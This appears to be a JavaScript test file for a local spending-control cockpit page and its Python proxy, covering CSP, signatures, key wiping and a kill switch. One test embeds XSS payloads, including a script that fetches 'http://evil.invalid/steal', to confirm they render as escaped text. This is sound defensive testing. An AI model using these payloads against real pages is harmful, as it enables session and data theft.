import test from "node:test";
import assert from "node:assert/strict";
import cp from "node:child_process";
import { webcrypto } from "node:crypto";
import fs from "node:fs";
import http from "node:http";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import readline from "node:readline";
import url from "node:url";

globalThis.crypto ??= webcrypto;

const HERE = path.dirname(url.fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(HERE, "..");
const COCKPIT_HTML_PATH = path.join(REPO_ROOT, "enclave", "valun_owner_cockpit.html");
const BRIDGE_PY_PATH = path.join(REPO_ROOT, "valun_core", "cockpit_bridge.py");
const PYTHON_BIN = process.env.PYTHON || "python";

function resolveValunRepoRoot() {
  const candidates = [process.env.VALUN_REPO_ROOT, REPO_ROOT].filter(Boolean);
  for (const cand of candidates) {
    const resolved = path.resolve(cand);
    if (fs.existsSync(path.join(resolved, "valun_core", "runtime_proxy.py"))) {
      return resolved;
    }
  }
  throw new Error("Could not locate valun_core/runtime_proxy.py; set VALUN_REPO_ROOT");
}

const VALUN_REPO_ROOT = resolveValunRepoRoot();

function bridgeCliArgs(cliFlags) {
  return [
    "-I",
    "-B",
    "-c",
    `import sys; sys.path.insert(0, ${JSON.stringify(VALUN_REPO_ROOT)}); `
      + `from valun_core.cockpit_bridge import main; `
      + `raise SystemExit(main(${JSON.stringify(cliFlags)}))`,
  ];
}

function sendRawTcpHttp(port, rawRequest) {
  return new Promise((resolve, reject) => {
    const sock = net.createConnection({ host: "127.0.0.1", port }, () => {
      sock.write(rawRequest);
    });
    const chunks = [];
    sock.on("data", (c) => chunks.push(c));
    sock.on("end", () => {
      const full = Buffer.concat(chunks).toString("utf8");
      const [head, ...rest] = full.split("\r\n\r\n");
      const statusMatch = /^HTTP\/1\.\d\s+(\d{3})\b/.exec(head || "");
      resolve({ status: statusMatch ? Number(statusMatch[1]) : 0, head, body: rest.join("\r\n\r\n") });
    });
    sock.on("error", reject);
  });
}

async function loadCockpitModuleFromHtml() {
  const html = fs.readFileSync(COCKPIT_HTML_PATH, "utf8");
  const match = /<script\s+type="module"\s+id="valun-owner-cockpit-module">([\s\S]*?)<\/script>/.exec(html);
  assert.ok(match, "Missing #valun-owner-cockpit-module inside valun_owner_cockpit.html");
  const tmpMjs = path.join(
    os.tmpdir(),
    `valun-owner-cockpit-extracted-${process.pid}-${Date.now()}-${Math.random().toString(16).slice(2)}.mjs`,
  );
  fs.writeFileSync(tmpMjs, match[1], "utf8");
  try {
    return await import(url.pathToFileURL(tmpMjs).href);
  } finally {
    try {
      fs.unlinkSync(tmpMjs);
    } catch {}
  }
}

const COCKPIT_MOD_PROMISE = loadCockpitModuleFromHtml();

// ---------------------------------------------------------------------------
// Strict W3C MiniDOM Harness (Throws immediately on any HTML-string XSS sink)
// ---------------------------------------------------------------------------

function escapeHtmlText(str) {
  return String(str)
    .replaceAll("&", "&amp;")
    .replaceAll("<", "&lt;")
    .replaceAll(">", "&gt;");
}

function escapeHtmlAttr(str) {
  return escapeHtmlText(str).replaceAll('"', "&quot;").replaceAll("'", "&#39;");
}

class MiniElement {
  constructor(tagName, ownerDocument) {
    this.tagName = String(tagName).toUpperCase();
    this.ownerDocument = ownerDocument;
    this.attributes = new Map();
    this.children = [];
    this.parentNode = null;
    this._text = "";
    this.disabled = false;
    this.hidden = false;
    this.value = "";
    this.checked = false;
    this.listeners = new Map();
  }

  get id() {
    return this.attributes.get("id") || "";
  }

  set id(val) {
    this.setAttribute("id", String(val));
  }

  get firstChild() {
    return this.children[0] || null;
  }

  set innerHTML(_v) {
    throw new Error("XSS_SINK_FORBIDDEN: innerHTML setter invoked");
  }

  get innerHTML() {
    throw new Error("XSS_SINK_FORBIDDEN: innerHTML getter invoked");
  }

  set outerHTML(_v) {
    throw new Error("XSS_SINK_FORBIDDEN: outerHTML setter invoked");
  }

  insertAdjacentHTML() {
    throw new Error("XSS_SINK_FORBIDDEN: insertAdjacentHTML invoked");
  }

  get textContent() {
    if (this.children.length === 0) return this._text;
    return this._text + this.children.map((c) => c.textContent).join("");
  }

  set textContent(val) {
    this.children = [];
    this._text = val === null || val === undefined ? "" : String(val);
  }

  setAttribute(name, value) {
    const key = String(name).toLowerCase();
    if (key.startsWith("on")) {
      throw new Error(`XSS_ATTR_FORBIDDEN: inline event handler attribute ${key}`);
    }
    const strVal = String(value);
    this.attributes.set(key, strVal);
    if (key === "id" && strVal) {
      this.ownerDocument._registerId(strVal, this);
    }
  }

  getAttribute(name) {
    const key = String(name).toLowerCase();
    return this.attributes.has(key) ? this.attributes.get(key) : null;
  }

  removeAttribute(name) {
    const key = String(name).toLowerCase();
    if (key === "id" && this.attributes.has("id")) {
      this.ownerDocument._unregisterId(this.attributes.get("id"), this);
    }
    this.attributes.delete(key);
  }

  appendChild(child) {
    if (!(child instanceof MiniElement)) {
      throw new Error("appendChild expects MiniElement");
    }
    this._text = "";
    child.parentNode = this;
    this.children.push(child);
    this._indexSubtree(child);
    return child;
  }

  removeChild(child) {
    const idx = this.children.indexOf(child);
    if (idx >= 0) {
      this.children.splice(idx, 1);
      child.parentNode = null;
    }
    return child;
  }

  replaceChildren(...nodes) {
    this._text = "";
    this.children = [];
    for (const n of nodes) {
      this.appendChild(n);
    }
  }

  _indexSubtree(node) {
    const id = node.getAttribute("id");
    if (id) this.ownerDocument._registerId(id, node);
    for (const c of node.children) this._indexSubtree(c);
  }

  addEventListener(type, fn) {
    if (!this.listeners.has(type)) this.listeners.set(type, []);
    this.listeners.get(type).push(fn);
  }

  click() {
    for (const fn of this.listeners.get("click") || []) {
      fn({ preventDefault() {}, target: this });
    }
  }

  findAll(predicate, acc = []) {
    if (predicate(this)) acc.push(this);
    for (const c of this.children) c.findAll(predicate, acc);
    return acc;
  }

  serializeHtml() {
    const tag = this.tagName.toLowerCase();
    let attrs = "";
    for (const [k, v] of this.attributes.entries()) {
      attrs += ` ${k}="${escapeHtmlAttr(v)}"`;
    }
    if (this.disabled) attrs += " disabled";
    if (this.hidden) attrs += " hidden";
    const inner = this.children.length > 0
      ? this.children.map((c) => c.serializeHtml()).join("")
      : escapeHtmlText(this._text);
    return `<${tag}${attrs}>${inner}</${tag}>`;
  }
}

class MiniDocument {
  constructor() {
    this._byId = new Map();
    this.body = new MiniElement("body", this);
    this.documentElement = this.body;
  }

  _registerId(id, el) {
    this._byId.set(id, el);
  }

  _unregisterId(id, el) {
    if (this._byId.get(id) === el) this._byId.delete(id);
  }

  createElement(tag) {
    return new MiniElement(tag, this);
  }

  getElementById(id) {
    return this._byId.get(String(id)) || null;
  }

  write() {
    throw new Error("XSS_SINK_FORBIDDEN: document.write invoked");
  }
}

// ---------------------------------------------------------------------------
// Python Subprocess & Fixture Helpers (Strictly Read-Only on VALUN_REPO_ROOT)
// ---------------------------------------------------------------------------

function runReadonlyPython(pyCode, extraEnv = {}) {
  const env = {
    ...process.env,
    PYTHONDONTWRITEBYTECODE: "1",
    ...extraEnv,
  };
  const bootstrap = `import sys; sys.path.insert(0, ${JSON.stringify(VALUN_REPO_ROOT)})\n${pyCode}`;
  return cp.execFileSync(PYTHON_BIN, ["-I", "-B", "-c", bootstrap], {
    cwd: os.tmpdir(),
    env,
    encoding: "utf8",
    maxBuffer: 16 * 1024 * 1024,
  }).trim();
}

async function spawnReadyJsonProcess(cmd, args, { env = {} } = {}) {
  const proc = cp.spawn(cmd, args, {
    cwd: os.tmpdir(),
    env: { ...process.env, PYTHONDONTWRITEBYTECODE: "1", ...env },
    stdio: ["ignore", "pipe", "pipe"],
  });

  let stderrBuf = "";
  proc.stderr.setEncoding("utf8");
  proc.stderr.on("data", (chunk) => {
    stderrBuf += chunk;
  });

  const rl = readline.createInterface({ input: proc.stdout });
  const readyInfo = await new Promise((resolve, reject) => {
    const timer = setTimeout(() => {
      reject(new Error(`Timed out waiting for ready JSON line. stderr=${stderrBuf}`));
    }, 20000);

    rl.once("line", (line) => {
      clearTimeout(timer);
      try {
        resolve(JSON.parse(line.trim()));
      } catch (err) {
        reject(new Error(`Malformed ready JSON line ${JSON.stringify(line)}: ${err.message}`));
      }
    });

    proc.once("exit", (code) => {
      clearTimeout(timer);
      reject(new Error(`Process exited early (code=${code}): ${stderrBuf}`));
    });
  });

  async function stop() {
    rl.close();
    if (proc.exitCode !== null) return;
    await new Promise((resolve) => {
      const killTimer = setTimeout(() => {
        if (process.platform === "win32") {
          cp.spawnSync("taskkill", ["/F", "/T", "/PID", String(proc.pid)], { stdio: "ignore" });
        } else {
          try {
            proc.kill("SIGKILL");
          } catch {}
        }
        resolve();
      }, 4000);

      proc.once("exit", () => {
        clearTimeout(killTimer);
        resolve();
      });

      if (process.platform === "win32") {
        cp.spawnSync("taskkill", ["/F", "/T", "/PID", String(proc.pid)], { stdio: "ignore" });
      } else {
        try {
          proc.kill("SIGTERM");
        } catch {}
      }
    });
  }

  return { proc, readyInfo, stop };
}

function rawHttpRequest({ host = "127.0.0.1", port, method = "GET", reqPath = "/", headers = {}, body = null }) {
  return new Promise((resolve, reject) => {
    const req = http.request({ host, port, method, path: reqPath, headers }, (res) => {
      const chunks = [];
      res.on("data", (c) => chunks.push(c));
      res.on("end", () => {
        const text = Buffer.concat(chunks).toString("utf8");
        resolve({ status: res.statusCode, headers: res.headers, text });
      });
    });
    req.on("error", reject);
    if (body !== null) req.write(body);
    req.end();
  });
}

// ===========================================================================
// 1. STATIC SECURITY AUDIT
// ===========================================================================

test("S1. Static Security Audit: zero external URLs/CDNs, strict loopback CSP, zero DOM XSS/eval/storage sinks, zero Ergo jargon", () => {
  const html = fs.readFileSync(COCKPIT_HTML_PATH, "utf8");

  // 1. Exact strict loopback-only CSP
  const expectedCsp =
    "default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; connect-src http://127.0.0.1:* http://localhost:* http://[::1]:*;";
  assert.ok(html.includes(expectedCsp), "Exact loopback-only Content-Security-Policy meta tag missing");

  // 2. Zero external script/link/font/CDN references and zero non-loopback URLs
  assert.equal(/<script\b[^>]*\bsrc\s*=/i.test(html), false, "External <script src=...> is forbidden");
  assert.equal(/<link\b/i.test(html), false, "<link> tags are forbidden in zero-CDN single-file cockpit");
  assert.equal(/@import\b/i.test(html), false, "CSS @import is forbidden");
  assert.equal(html.includes("https://"), false, "External https:// URLs are forbidden");

  const urlMatches = html.match(/https?:\/\/[^\s"'`<>;)]+/gi) || [];
  assert.ok(urlMatches.length >= 2, "Expected loopback http://127.0.0.1 / http://localhost references");
  for (const u of urlMatches) {
    assert.ok(
      /^http:\/\/(127\.0\.0\.1|localhost|\[::1\])(:\*|:8787)?$/i.test(u),
      `Non-loopback URL detected in valun_owner_cockpit.html: ${u}`,
    );
  }

  for (const cdnToken of [
    "fonts.googleapis.com",
    "fonts.gstatic.com",
    "cdn.",
    "unpkg.com",
    "jsdelivr.net",
    "cdnjs.cloudflare.com",
  ]) {
    assert.equal(html.toLowerCase().includes(cdnToken), false, `Forbidden CDN reference: ${cdnToken}`);
  }

  // 3. Zero DOM XSS sinks, code-eval sinks, or persistent browser secret storage
  for (const sink of [
    "innerHTML",
    "outerHTML",
    "insertAdjacentHTML",
    "document.write",
    "document.writeln",
    "eval(",
    "new Function",
    "Function(",
    "localStorage",
    "sessionStorage",
    "indexedDB",
    "document.cookie",
  ]) {
    assert.equal(html.includes(sink), false, `Forbidden sink or persistent storage token found: ${sink}`);
  }

  // 4. Zero Ergo jargon leaks anywhere in HTML/CSS/JS; plain safety & economic language present
  const lowerHtml = html.toLowerCase();
  for (const jargon of [
    "ergo",
    "nanoerg",
    "ergotree",
    "ergobox",
    "sigma",
    "utxo",
    "eutxo",
    "autolykos",
    "nipopow",
    "scorex",
  ]) {
    assert.equal(lowerHtml.includes(jargon), false, `Forbidden Ergo jargon leak in cockpit: ${jargon}`);
  }
  assert.equal(/\bavl\b/i.test(html), false, "Forbidden AVL jargon leak in cockpit");

  for (const requiredTerm of [
    "Hard Cap",
    "Sub-Warrant",
    "Kill Switch",
    "SET CAP -&gt; $0",
    "Netted Compression",
    "Cryptographic Proof",
    "VALUNPQ1",
    "ERC-8004",
  ]) {
    assert.ok(html.includes(requiredTerm), `Missing required plain-language safety concept: ${requiredTerm}`);
  }
});

// ===========================================================================
// 2. CRYPTOGRAPHIC PARITY & EPHEMERAL RAM VAULT ZEROIZATION
// ===========================================================================

test("S2. Cryptographic Python-to-JS Schnorr parity & EphemeralOwnerVault RAM isolation/zeroization", async () => {
  const C = await COCKPIT_MOD_PROMISE;

  const pyFixtureJson = runReadonlyPython(`
import json
from valun_core import passport as P, runtime_proxy as RP
from valun_core.pq_hybrid_envelope import generate_hybrid_keypair
from valun_core.schnorr import KeyPair

owner_kp = KeyPair.from_seed(b"cockpit-parity-owner")
root_kp = KeyPair.from_seed(b"cockpit-parity-root")
pp = P.create_passport(owner_kp, root_agent_key=root_kp, unit="SATS", now=1760000000)
store = P.PassportStateStore(":memory:")
with RP.PassportRuntime(pp, store, owns_store=True, clock=lambda: 1760000010) as rt:
    denied = rt.handle_jsonrpc(json.dumps({
        "jsonrpc": "2.0",
        "id": 1,
        "method": "tools/call",
        "params": {"name": "valun_pay", "arguments": {"domain": "127.0.0.1", "amount": "100", "request_id": "r1"}}
    }))
    receipt = denied["result"]["structuredContent"]["denial_receipt"]
print(json.dumps({
    "owner_sk_hex": owner_kp.secret_bytes.hex(),
    "owner_pk_hex": owner_kp.pubkey.hex(),
    "root_pk_hex": root_kp.pubkey.hex(),
    "passport_id": pp.passport_id,
    "denial_receipt": receipt,
}))
`);
  const fx = JSON.parse(pyFixtureJson);

  // 1. Pubkey derivation & denial receipt verification parity
  assert.equal(C.derivePubkeyHex(fx.owner_sk_hex), fx.owner_pk_hex);
  assert.equal(C.verifyDenialReceipt(fx.denial_receipt, fx.root_pk_hex), true);

  const tamperedReceipt = { ...fx.denial_receipt, reason: "tampered reason" };
  assert.equal(C.verifyDenialReceipt(tamperedReceipt, fx.root_pk_hex), false);

  // 2. Ephemeral vault holds secret strictly inside closure and wipes on lock()
  const vault = C.createEphemeralOwnerVault();
  assert.equal(vault.isUnlocked(), false);
  vault.unlock({ ownerKeyHex: fx.owner_sk_hex });
  assert.equal(vault.isUnlocked(), true);
  assert.equal(vault.ownerPubkeyHex(), fx.owner_pk_hex);
  assert.equal(JSON.stringify(vault).includes(fx.owner_sk_hex), false);
  assert.equal(Object.getOwnPropertySymbols(vault).length, 0);

  // 3. JS-signed OwnerPolicy + signAdminRequest headers verify True in Python PassportRuntime!
  const jsSignedPolicy = vault.buildSignedPolicy({
    passportId: fx.passport_id,
    rootAgentPubkey: fx.root_pk_hex,
    policySeq: 1,
    unit: "SATS",
    rootCap: 15000,
    perTxCap: 5000,
    dailyCap: 15000,
    allowedDomains: ["localhost", "127.0.0.1"],
    allowedSchemes: ["valun-netted", "https"],
    killSwitch: false,
    maxDelegationDepth: 3,
    issuedAt: 1760000020,
  });
  const bodyBytes = new TextEncoder().encode(C.jcsStringify(jsSignedPolicy));
  const jsAdminHeaders = vault.buildAdminHeaders({
    method: "POST",
    path: "/admin/policy",
    passportId: fx.passport_id,
    bodyBytes,
    timestamp: 1760000020,
  });

  const pyVerifyOut = runReadonlyPython(
    `
import json, os
from valun_core import passport as P, runtime_proxy as RP
from valun_core.schnorr import KeyPair

inp = json.loads(os.environ["JS_SIGNED_PAYLOAD"])
owner_kp = KeyPair.from_seed(b"cockpit-parity-owner")
root_kp = KeyPair.from_seed(b"cockpit-parity-root")
pp = P.create_passport(owner_kp, root_agent_key=root_kp, passport_id=inp["passport_id"], unit="SATS", now=1760000000)
store = P.PassportStateStore(":memory:")
with RP.PassportRuntime(pp, store, owns_store=True, clock=lambda: 1760000025) as rt:
    body = inp["body_str"].encode("utf-8")
    mode = rt.verify_admin_request(method="POST", path="/admin/policy", body=body, headers=inp["headers"])
    res = rt.install_owner_policy(json.loads(inp["body_str"]))
print(json.dumps({"auth_mode": mode, "res": res}))
`,
    {
      JS_SIGNED_PAYLOAD: JSON.stringify({
        passport_id: fx.passport_id,
        body_str: C.jcsStringify(jsSignedPolicy),
        headers: jsAdminHeaders,
      }),
    },
  );
  const pyVer = JSON.parse(pyVerifyOut);
  assert.equal(pyVer.auth_mode, "owner_sig");
  assert.equal(pyVer.res.ok, true);
  assert.equal(pyVer.res.root_cap, 15000);
  assert.equal(pyVer.res.policy_seq, 1);

  // 4. Locking the vault zeroizes closure key and fails closed
  vault.lock();
  assert.equal(vault.isUnlocked(), false);
  assert.equal(vault.ownerPubkeyHex(), null);
  assert.throws(
    () => vault.buildAdminHeaders({ method: "POST", path: "/admin/policy", passportId: fx.passport_id, bodyBytes }),
    (err) => err.code === "E_ADMIN_AUTH_REQUIRED",
  );
});

// ===========================================================================
// 3. XSS IMMUNIZATION & HOSTILE PAYLOAD ESCAPING TEST
// ===========================================================================

test("S3. XSS Immunization Test: hostile HTML/JS payloads in agent memos, domains, and denial reasons render 100% as escaped text", async () => {
  const C = await COCKPIT_MOD_PROMISE;
  const doc = new MiniDocument();

  const imgXss = "<img src=x onerror=alert(1)>";
  const scriptXss = '"><script>fetch("http://evil.invalid/steal")</script>';
  const svgXss = "<svg/onload=alert(document.cookie)>";
  const jsUrlXss = "javascript:alert(1)";

  const hostileTelemetry = {
    ok: true,
    passport: {
      passport_id: `id-${imgXss}`,
      envelope_magic: `VALUNPQ1-${svgXss}`,
      envelope_bytes: 2918,
      unit: "SATS",
      root_cap_sats: 20000,
      per_tx_cap_sats: 5000,
      daily_cap_sats: 20000,
      allowed_domains: [imgXss, "127.0.0.1"],
      allowed_schemes: ["https"],
    },
    warrants: [
      {
        warrant_id: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
        parent_warrant_id: null,
        label: `RogueWorker ${imgXss}`,
        depth: 1,
        status: "ACTIVE",
        cap: 5000,
        remaining: 5000,
        domains: [imgXss, scriptXss],
        issued_at: 1800000000,
        expires_at: 1800000060,
        last_heartbeat_at: 1800000000,
        heartbeat_lease_sec: 30,
      },
    ],
    denials: [
      {
        error_code: `E_DOMAIN_DENIED_${imgXss}`,
        tool: `valun_pay_${svgXss}`,
        domain: imgXss,
        memo: `Prompt injection ${scriptXss}`,
        reason: `Rejected hostile target ${imgXss} and ${svgXss}`,
        blocked_amount: 50000,
        leaked_amount: 0,
      },
    ],
    netting: {
      gross_sats: 9500,
      cancelled_sats: 9000,
      residual_sats: 500,
      compression_pct: 94.74,
    },
    bitcoin_spv: {
      network: `regtest-${imgXss}`,
      txid: `tx-${scriptXss}`,
      amount_sats: 500,
      confirmations: 6,
      block_height: 108,
      merkle_depth: 1,
      verified: true,
    },
    erc8004: {
      evidence_hash: `sha256:${imgXss}`,
      proof_url: jsUrlXss,
      validation_score: 100,
      verify_elapsed_ms: 11.3,
      node_verified: true,
    },
  };

  const state = C.ingestSwarmTelemetry(hostileTelemetry, C.createCockpitState(), 1800000010);
  assert.equal(state.erc8004.safeProofUrl, null, "javascript: proof_url must be rejected fail-closed");
  assert.equal(C.sanitizeProofViewerUrl("javascript:alert(1)"), null);
  assert.equal(C.sanitizeProofViewerUrl("data:text/html,<script>alert(1)</script>"), null);
  assert.equal(C.sanitizeProofViewerUrl("https://evil.invalid/valun_proof_viewer.html#proof=v1z.abc"), null);
  assert.equal(C.sanitizeProofViewerUrl("valun_proof_viewer.html?proof=v1z.abc#proof=v1z.abc"), null);

  C.renderCockpitDom(doc, state);
  const serialized = doc.body.serializeHtml();

  // Zero injected HTML elements or event attributes exist anywhere in the DOM tree
  const allElements = doc.body.findAll(() => true);
  for (const el of allElements) {
    assert.notEqual(el.tagName, "SCRIPT", "Injected <script> tag detected in DOM");
    assert.notEqual(el.tagName, "IMG", "Injected <img> tag detected in DOM");
    assert.notEqual(el.tagName, "SVG", "Injected <svg> tag detected in dynamic DOM");
    for (const attrName of el.attributes.keys()) {
      assert.equal(attrName.startsWith("on"), false, `Event handler attribute ${attrName} detected`);
    }
  }

  // Raw unescaped XSS tags must NEVER appear in serialized HTML; escaped entities MUST appear
  assert.equal(serialized.includes("<img src=x onerror=alert(1)>"), false);
  assert.equal(serialized.includes("<script>"), false);
  assert.equal(serialized.includes("<svg/onload="), false);
  assert.ok(serialized.includes("&lt;img src=x onerror=alert(1)&gt;"));
  assert.ok(serialized.includes("&lt;script&gt;"));

  // Proof launcher buttons are disabled when proof_url was hostile javascript:alert(1)
  assert.equal(doc.getElementById("btn-copy-proof-url").disabled, true);
  assert.equal(doc.getElementById("btn-open-proof-viewer").disabled, true);
});

// ===========================================================================
// 4. LIVE LOOPBACK `valun-proxy` INTEGRATION TEST
// ===========================================================================

test("S4. Live Loopback valun-proxy Integration: 403 unauth /admin/policy, signed denials, cascading sub-warrant revoke, and $0 Kill Switch", async (t) => {
  const C = await COCKPIT_MOD_PROMISE;
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "valun-cockpit-live-"));

  let proxyProc = null;
  t.after(async () => {
    if (proxyProc) await proxyProc.stop();
    try {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    } catch {}
  });

  // 1. Provision a real VALUNPQ1 passport (20,000 sat root cap, 5,000 sat per-tx cap) in isolated tmpDir
  const setupJson = runReadonlyPython(
    `
import json, os, secrets
from pathlib import Path
from valun_core import delegation as D, passport as P
from valun_core.pq_hybrid_envelope import generate_hybrid_keypair
from valun_core.schnorr import KeyPair

work = Path(os.environ["COCKPIT_TMP"])
owner_kp = KeyPair.from_seed(b"cockpit-live-owner")
root_kp = KeyPair.from_seed(b"cockpit-live-root")
worker1_kp = KeyPair.from_seed(b"cockpit-live-worker1")
worker2_kp = KeyPair.from_seed(b"cockpit-live-worker2")

seal_seed = secrets.token_bytes(96)
seal_kp = generate_hybrid_keypair(seed96=seal_seed)
seal_path = work / "host.seal.key"
seal_path.write_text(seal_seed.hex() + "\\n", encoding="ascii")

pp = P.create_passport(owner_kp, root_agent_key=root_kp, unit="SATS")
pol = P.OwnerPolicy.sign_new(
    owner_kp,
    passport_id=pp.passport_id,
    root_agent_pubkey=root_kp.pubkey.hex(),
    policy_seq=1,
    unit="SATS",
    root_cap=20000,
    per_tx_cap=5000,
    daily_cap=20000,
    allowed_domains=["127.0.0.1", "localhost"],
    allowed_schemes=["http", "https", "valun-netted"],
    max_delegation_depth=3,
)
P.apply_owner_policy(pp, pol)
pp_path = work / "live.valun"
P.export_passport_file(pp, pp_path, seal_kp)

print(json.dumps({
    "passport_path": str(pp_path),
    "seal_key_path": str(seal_path),
    "state_db_path": str(work / "proxy.sqlite"),
    "passport_id": pp.passport_id,
    "owner_sk_hex": owner_kp.secret_bytes.hex(),
    "owner_pk_hex": owner_kp.pubkey.hex(),
    "root_pk_hex": root_kp.pubkey.hex(),
    "worker1_sk_hex": worker1_kp.secret_bytes.hex(),
    "worker1_pk_hex": worker1_kp.pubkey.hex(),
    "worker2_pk_hex": worker2_kp.pubkey.hex(),
    "unsigned_kill_policy": P.OwnerPolicy.sign_new(
        owner_kp,
        passport_id=pp.passport_id,
        root_agent_pubkey=root_kp.pubkey.hex(),
        policy_seq=2,
        unit="SATS",
        root_cap=0,
        per_tx_cap=0,
        daily_cap=0,
        allowed_domains=[],
        allowed_schemes=["https"],
        kill_switch=True,
        max_delegation_depth=0,
    ).to_dict(),
}))
`,
    { COCKPIT_TMP: tmpDir },
  );
  const setup = JSON.parse(setupJson);

  // 2. Spawn real out-of-process Python `valun-proxy` on 127.0.0.1 ephemeral port
  const proxyBootstrap = [
    "-I",
    "-B",
    "-c",
    `import sys; sys.path.insert(0, ${JSON.stringify(VALUN_REPO_ROOT)}); `
      + `from valun_core.runtime_proxy import main; `
      + `raise SystemExit(main(["--passport", ${JSON.stringify(setup.passport_path)}, `
      + `"--seal-key", ${JSON.stringify(setup.seal_key_path)}, `
      + `"--state-db", ${JSON.stringify(setup.state_db_path)}, `
      + `"--transport", "http", "--host", "127.0.0.1", "--port", "0"]))`,
  ];
  proxyProc = await spawnReadyJsonProcess(PYTHON_BIN, proxyBootstrap);
  const proxyBaseUrl = `http://${proxyProc.readyInfo.host}:${proxyProc.readyInfo.port}`;

  const vault = C.createEphemeralOwnerVault();
  const state = C.createCockpitState();
  const client = new C.ValunCockpitClient({ proxyUrl: proxyBaseUrl, vault, state });

  const h0 = await client.fetchHealth();
  assert.equal(h0.ok, true);
  assert.equal(h0.passport_id, setup.passport_id);
  assert.equal(h0.remaining, 20000);
  assert.equal(state.rootCap, 20000);

  // (a) Unauthenticated `/admin/policy` fails closed with HTTP 403 + verified denial receipt!
  await assert.rejects(
    () => client.triggerKillSwitch(),
    (err) => err.code === "E_ADMIN_AUTH_REQUIRED",
  );
  const unauthResp = await client.postRawAdminPolicy(setup.unsigned_kill_policy, {});
  assert.equal(unauthResp.status, 403);
  assert.equal(unauthResp.data.ok, false);
  assert.equal(unauthResp.data.error_code, "E_ADMIN_AUTH_REQUIRED");
  assert.equal(C.verifyDenialReceipt(unauthResp.data.denial_receipt, setup.root_pk_hex), true);
  assert.equal(state.denials[0].errorCode, "E_ADMIN_AUTH_REQUIRED");
  assert.equal(state.denials[0].sigStatus, "CRYPTO_VERIFIED");

  // Confirm cap did NOT change after unauthenticated attempt
  const hAfterUnauth = await client.fetchHealth();
  assert.equal(hAfterUnauth.remaining, 20000);
  assert.equal(hAfterUnauth.status, "active");

  // (b) Live policy denials (`E_PER_TX_CAP` and `E_DOMAIN_DENIED`) stream with verified Schnorr receipts
  const perTxDenied = await client.callMcpTool("valun_pay", {
    domain: "127.0.0.1",
    amount: "8000", // > 5,000 per_tx_cap
    request_id: "live-pertx-test",
  });
  assert.equal(perTxDenied.ok, false);
  assert.equal(perTxDenied.error_code, "E_PER_TX_CAP");
  assert.equal(C.verifyDenialReceipt(perTxDenied.denial_receipt, setup.root_pk_hex), true);

  const domDenied = await client.callMcpTool("valun_pay", {
    domain: "rogue-exfil.invalid",
    amount: "100",
    request_id: "live-domain-test",
  });
  assert.equal(domDenied.ok, false);
  assert.equal(domDenied.error_code, "E_DOMAIN_DENIED");
  assert.equal(C.verifyDenialReceipt(domDenied.denial_receipt, setup.root_pk_hex), true);

  // (c) Mint recursive Depth 1 -> Depth 2 sub-warrants, then authenticated REVOKE reclaims budget cleanly!
  const mintD1 = await client.mintSubWarrant({
    delegatePubkey: setup.worker1_pk_hex,
    cap: 6000,
    domains: ["127.0.0.1"],
    schemes: ["http", "https"],
    ttlSec: 60,
    heartbeatLeaseSec: 30,
    label: "Coder-Depth1",
  });
  assert.equal(mintD1.ok, true);
  const d1Warrant = mintD1.warrant;
  assert.equal(state.reserved, 6000);
  assert.equal(state.remaining, 14000);

  // Mint Depth 2 child signed by worker1_kp
  const childSignedJson = runReadonlyPython(
    `
import json, os
from valun_core import delegation as D, passport as P
from valun_core.schnorr import KeyPair

inp = json.loads(os.environ["CHILD_MINT_IN"])
w1_kp = KeyPair.from_secret(bytes.fromhex(inp["w1_sk"]))
parent_sw = D.SubWarrant.from_dict(inp["parent_warrant"], verify=True)
pol = P.OwnerPolicy.from_dict(inp["policy_stub"], verify=False)
child = D.mint_subwarrant(
    issuer_signer=w1_kp,
    policy=pol,
    delegate_pubkey=inp["w2_pk"],
    cap=2500,
    ttl_sec=45,
    domains=["127.0.0.1"],
    schemes=["https"],
    parent=parent_sw,
    parent_remaining=6000,
)
print(json.dumps(child.to_dict()))
`,
    {
      CHILD_MINT_IN: JSON.stringify({
        w1_sk: setup.worker1_sk_hex,
        w2_pk: setup.worker2_pk_hex,
        parent_warrant: d1Warrant,
        policy_stub: {
          ...setup.unsigned_kill_policy,
          policy_seq: 1,
          root_cap: 20000,
          per_tx_cap: 5000,
          daily_cap: 20000,
          allowed_domains: ["127.0.0.1", "localhost"],
          allowed_schemes: ["http", "https", "valun-netted"],
          kill_switch: false,
          max_delegation_depth: 3,
        },
      }),
    },
  );
  const mintD2 = await client.mintSubWarrant({
    signedWarrant: JSON.parse(childSignedJson),
    label: "Auditor-Depth2",
  });
  assert.equal(mintD2.ok, true);
  assert.equal(state.warrants.length, 2);

  // Unlock owner vault in ephemeral RAM and trigger 1-click cascading REVOKE on Depth 1
  vault.unlock({ ownerKeyHex: setup.owner_sk_hex });
  const revRes = await client.revokeSubWarrant(d1Warrant.warrant_id);
  assert.equal(revRes.ok, true);
  assert.equal(revRes.status, "REVOKED");
  assert.equal(revRes.revoked_ids.length, 2);
  assert.equal(revRes.reclaimed_to_root, "6000");
  assert.equal(state.reserved, 0);
  assert.equal(state.remaining, 20000);
  assert.equal(state.warrants.every((w) => w.status === "REVOKED" && w.remaining === 0), true);

  // (d) Authenticated Emergency Kill Switch drops root cap to 0 ($0.00) and blocks all spend
  const ksRes = await client.triggerKillSwitch();
  assert.equal(ksRes.ok, true);
  assert.equal(ksRes.root_cap, 0);
  assert.equal(ksRes.remaining, 0);
  assert.equal(ksRes.kill_switch, true);
  assert.equal(state.rootCap, 0);
  assert.equal(state.killSwitch, true);

  const postKillPay = await client.callMcpTool("valun_pay", {
    domain: "127.0.0.1",
    amount: "1",
    request_id: "post-kill-1sat",
  });
  assert.equal(postKillPay.ok, false);
  assert.equal(postKillPay.error_code, "E_KILL_SWITCH");
  assert.equal(C.verifyDenialReceipt(postKillPay.denial_receipt, setup.root_pk_hex), true);

  // Stale policy_seq replay is rejected with HTTP 409 E_ROLLBACK_REJECTED
  await assert.rejects(
    () =>
      client.submitPolicyUpdate({
        rootCap: 10000,
        perTxCap: 5000,
        dailyCap: 10000,
        allowedDomains: ["127.0.0.1"],
        killSwitch: false,
        policySeq: ksRes.policy_seq, // stale!
      }),
    (err) => err.code === "E_ROLLBACK_REJECTED",
  );
});

// ===========================================================================
